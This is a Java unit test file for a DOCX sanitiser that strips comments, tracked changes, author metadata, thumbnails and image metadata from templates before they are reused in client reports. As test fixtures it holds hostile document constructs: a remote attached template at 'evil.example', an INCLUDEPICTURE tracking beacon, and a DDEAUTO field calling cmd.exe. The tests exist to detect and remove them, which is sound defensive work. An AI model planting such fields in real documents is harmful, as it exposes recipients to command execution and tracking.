package app.lightmove.api.core.docx.service;

import static app.lightmove.api.core.docx.service.TestDocx.p;
import static org.assertj.core.api.Assertions.assertThat;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.time.Clock;
import java.time.Instant;
import java.time.ZoneOffset;
import org.junit.jupiter.api.Test;

/** What a stranger's template must not carry into a client's report, and what it keeps. */
class DocxSanitiserTest {

    private static final Clock CLOCK = Clock.fixed(Instant.parse("2026-11-29T10:00:00Z"), ZoneOffset.UTC);

    @Test
    void dropsCommentsTrackedChangesBoundDataAndAuthorsButKeepsTheText() {
        String body = "<w:p><w:commentRangeStart w:id=\"0\"/><w:r><w:t>Name: </w:t></w:r>"
                + "<w:ins w:id=\"1\" w:author=\"A\"><w:r><w:t>xxx</w:t></w:r></w:ins>"
                + "<w:del w:id=\"2\" w:author=\"A\"><w:r><w:delText>Jane Doe</w:delText></w:r></w:del>"
                + "<w:commentRangeEnd w:id=\"0\"/><w:r><w:commentReference w:id=\"0\"/></w:r></w:p>"
                + "<w:sdt><w:sdtPr><w:dataBinding w:xpath=\"/x\" w:storeItemID=\"{1}\"/></w:sdtPr><w:sdtContent>"
                + p("Bound value") + "</w:sdtContent></w:sdt>";
        DocxPackage docx = DocxPackage.read(TestDocx.withBody(body));
        docx.put("word/comments.xml", "<w:comments/>".getBytes(StandardCharsets.UTF_8));
        docx.put("customXml/item1.xml", "<x>Jane Doe</x>".getBytes(StandardCharsets.UTF_8));

        DocxSanitiser.clean(docx, CLOCK);

        String document = new String(docx.part(DocxPackage.DOCUMENT).orElseThrow(), StandardCharsets.UTF_8);
        assertThat(TestDocx.paragraphs(docx.write())).containsExactly("Name: xxx", "Bound value");
        assertThat(document).doesNotContain("Jane Doe").doesNotContain("comment").doesNotContain("w:sdt")
                .doesNotContain("w:ins");
        assertThat(docx.partNames()).doesNotContain("word/comments.xml", "customXml/item1.xml");
        String core = new String(docx.part(DocxPackage.CORE_PROPERTIES).orElseThrow(), StandardCharsets.UTF_8);
        String app = new String(docx.part(DocxPackage.APP_PROPERTIES).orElseThrow(), StandardCharsets.UTF_8);
        assertThat(core).doesNotContain("Jane Doe").doesNotContain("Template Author");
        assertThat(app).doesNotContain("jane@example.com").doesNotContain("Someone");
    }

    @Test
    void dropsAnExternalTargetButKeepsAHyperlink() {
        DocxPackage docx = DocxPackage.read(TestDocx.withBody(p("Text")));
        docx.put("word/_rels/document.xml.rels", ("<Relationships xmlns=\"" + DocxXml.PACKAGE_RELATIONSHIPS + "\">"
                + "<Relationship Id=\"rIdA\" Type=\"x/attachedTemplate\" Target=\"http://evil.example/t.dotm\""
                + " TargetMode=\"External\"/>"
                + "<Relationship Id=\"rIdB\" Type=\"x/hyperlink\" Target=\"https://firm.example\""
                + " TargetMode=\"External\"/>"
                + "</Relationships>").getBytes(StandardCharsets.UTF_8));

        DocxSanitiser.clean(docx, CLOCK);

        String relationships = new String(docx.part("word/_rels/document.xml.rels").orElseThrow(),
                StandardCharsets.UTF_8);
        assertThat(relationships).doesNotContain("evil.example").contains("firm.example");
    }

    @Test
    void anIdRemovedInOnePartLeavesTheSameIdInAnotherAlone() {
        DocxPackage docx = DocxPackage.read(TestDocx.with(p("Text"), TestDocx.pictureParagraph("Logo")
                .replace("rIdOld", "rId1")));
        docx.put("word/_rels/settings.xml.rels", relationships("<Relationship Id=\"rId1\" Type=\"x/attachedTemplate\""
                + " Target=\"file:///templates/Firm.dotx\" TargetMode=\"External\"/>"));
        docx.put("word/settings.xml", ("<w:settings xmlns:w=\"" + DocxXml.W + "\" xmlns:r=\"" + DocxXml.R + "\">"
                + "<w:attachedTemplate r:id=\"rId1\"/><w:docVars><w:docVar w:name=\"Candidate\" w:val=\"Jane Doe\"/>"
                + "</w:docVars></w:settings>").getBytes(StandardCharsets.UTF_8));

        DocxSanitiser.clean(docx, CLOCK);

        assertThat(text(docx, "word/header1.xml")).contains("r:embed=\"rId1\"");
        assertThat(text(docx, "word/settings.xml")).doesNotContain("attachedTemplate").doesNotContain("Jane Doe");
    }

    @Test
    void dropsTheThumbnailAndCustomPropertiesAnEarlierDocumentLeft() {
        DocxPackage docx = DocxPackage.read(TestDocx.withBody(p("Text")));
        docx.put("_rels/.rels", relationships("<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/"
                + "officeDocument/2006/relationships/officeDocument\" Target=\"word/document.xml\"/>"
                + "<Relationship Id=\"rId2\" Type=\"http://schemas.openxmlformats.org/package/2006/relationships/"
                + "metadata/thumbnail\" Target=\"docProps/thumbnail.jpeg\"/>"
                + "<Relationship Id=\"rId3\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/"
                + "relationships/custom-properties\" Target=\"docProps/custom.xml\"/>"));
        docx.put("docProps/thumbnail.jpeg", new byte[] {(byte) 0xFF, (byte) 0xD8, (byte) 0xFF, (byte) 0xD9});
        docx.put("docProps/custom.xml", "<Properties>Jane Doe</Properties>".getBytes(StandardCharsets.UTF_8));

        DocxSanitiser.clean(docx, CLOCK);

        assertThat(docx.partNames()).doesNotContain("docProps/thumbnail.jpeg", "docProps/custom.xml")
                .contains(DocxPackage.DOCUMENT);
        assertThat(text(docx, "_rels/.rels")).contains("officeDocument").doesNotContain("thumbnail")
                .doesNotContain("custom-properties");
    }

    @Test
    void aFieldThatFetchesOrRunsLosesItsInstructionAndKeepsWhatItShowed() {
        String fetching = "<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r>"
                + "<w:r><w:instrText xml:space=\"preserve\"> INCLUDEPICTURE \"https://tracker.example/p.png\" \\d"
                + " </w:instrText></w:r>"
                + "<w:r><w:fldChar w:fldCharType=\"separate\"/></w:r><w:r><w:t>Shown</w:t></w:r>"
                + "<w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>"
                + "<w:p><w:fldSimple w:instr=\" DDEAUTO c:\\\\windows\\\\cmd.exe \"><w:r><w:t>Also shown</w:t></w:r>"
                + "</w:fldSimple></w:p>"
                + "<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r><w:r><w:instrText> PAGE </w:instrText></w:r>"
                + "<w:r><w:fldChar w:fldCharType=\"separate\"/></w:r><w:r><w:t>1</w:t></w:r>"
                + "<w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>";
        DocxPackage docx = DocxPackage.read(TestDocx.withBody(fetching));

        DocxSanitiser.clean(docx, CLOCK);

        String document = text(docx, DocxPackage.DOCUMENT);
        assertThat(document).doesNotContain("INCLUDEPICTURE").doesNotContain("tracker.example")
                .doesNotContain("DDEAUTO").contains("PAGE");
        assertThat(TestDocx.paragraphs(docx.write())).containsExactly("Shown", "Also shown", "1");
    }

    @Test
    void refusesMacrosByTheirPartOrContentType() {
        DocxPackage withProject = DocxPackage.read(TestDocx.withBody(p("Text")));
        withProject.put("word/vbaProject.bin", new byte[] {1});

        assertThat(DocxSanitiser.holdsMacros(withProject)).isTrue();
        DocxPackage withControl = DocxPackage.read(TestDocx.withBody(p("Text")));
        withControl.put("word/activeX/activeX1.xml", "<ax:ocx/>".getBytes(StandardCharsets.UTF_8));
        assertThat(DocxSanitiser.holdsMacros(withControl)).isTrue();
        assertThat(DocxSanitiser.holdsMacros(DocxPackage.read(TestDocx.withBody(p("Text"))))).isFalse();
    }

    @Test
    void dropsAPicturesMetadataAndKeepsItsPixels() throws IOException {
        byte[] png = TestDocx.pngOf(4, 4).content();
        byte[] tagged = withTextChunk(png, "Author", "Template Author");

        byte[] cleaned = DocxSanitiser.withoutMetadata(tagged);

        assertThat(new String(cleaned, StandardCharsets.ISO_8859_1)).doesNotContain("Template Author");
        assertThat(cleaned).isEqualTo(png);
        byte[] jpeg = {(byte) 0xFF, (byte) 0xD8, (byte) 0xFF, (byte) 0xE1, 0, 6, 'E', 'x', 'i', 'f',
                (byte) 0xFF, (byte) 0xDA, 0, 2, 9, (byte) 0xFF, (byte) 0xD9};
        assertThat(DocxSanitiser.withoutMetadata(jpeg)).containsExactly((byte) 0xFF, (byte) 0xD8, (byte) 0xFF,
                (byte) 0xDA, 0, 2, 9, (byte) 0xFF, (byte) 0xD9);
    }

    @Test
    void answersTheFontsTheTextAsksFor() {
        DocxPackage docx = DocxPackage.read(TestDocx.withBody(p("Text")));
        docx.put("word/fontTable.xml", ("<w:fonts xmlns:w=\"" + DocxXml.W + "\"><w:font w:name=\"Poppins\"/>"
                + "<w:font w:name=\"Calibri\"/></w:fonts>").getBytes(StandardCharsets.UTF_8));

        assertThat(DocxSanitiser.clean(docx, CLOCK)).containsExactly("Calibri", "Poppins");
    }

    private static byte[] relationships(String inside) {
        return ("<Relationships xmlns=\"" + DocxXml.PACKAGE_RELATIONSHIPS + "\">" + inside + "</Relationships>")
                .getBytes(StandardCharsets.UTF_8);
    }

    private static String text(DocxPackage docx, String partName) {
        return new String(docx.part(partName).orElseThrow(), StandardCharsets.UTF_8);
    }

    /** {@code png} with a tEXt chunk inserted after its header. */
    private static byte[] withTextChunk(byte[] png, String key, String value) throws IOException {
        byte[] data = (key + "\0" + value).getBytes(StandardCharsets.ISO_8859_1);
        ByteArrayOutputStream chunk = new ByteArrayOutputStream();
        chunk.write(new byte[] {0, 0, 0, (byte) data.length});
        chunk.write("tEXt".getBytes(StandardCharsets.US_ASCII));
        chunk.write(data);
        chunk.write(new byte[] {0, 0, 0, 0});
        int afterHeader = 8 + 12 + 13;
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(png, 0, afterHeader);
        out.write(chunk.toByteArray());
        out.write(png, afterHeader, png.length - afterHeader);
        return out.toByteArray();
    }
}
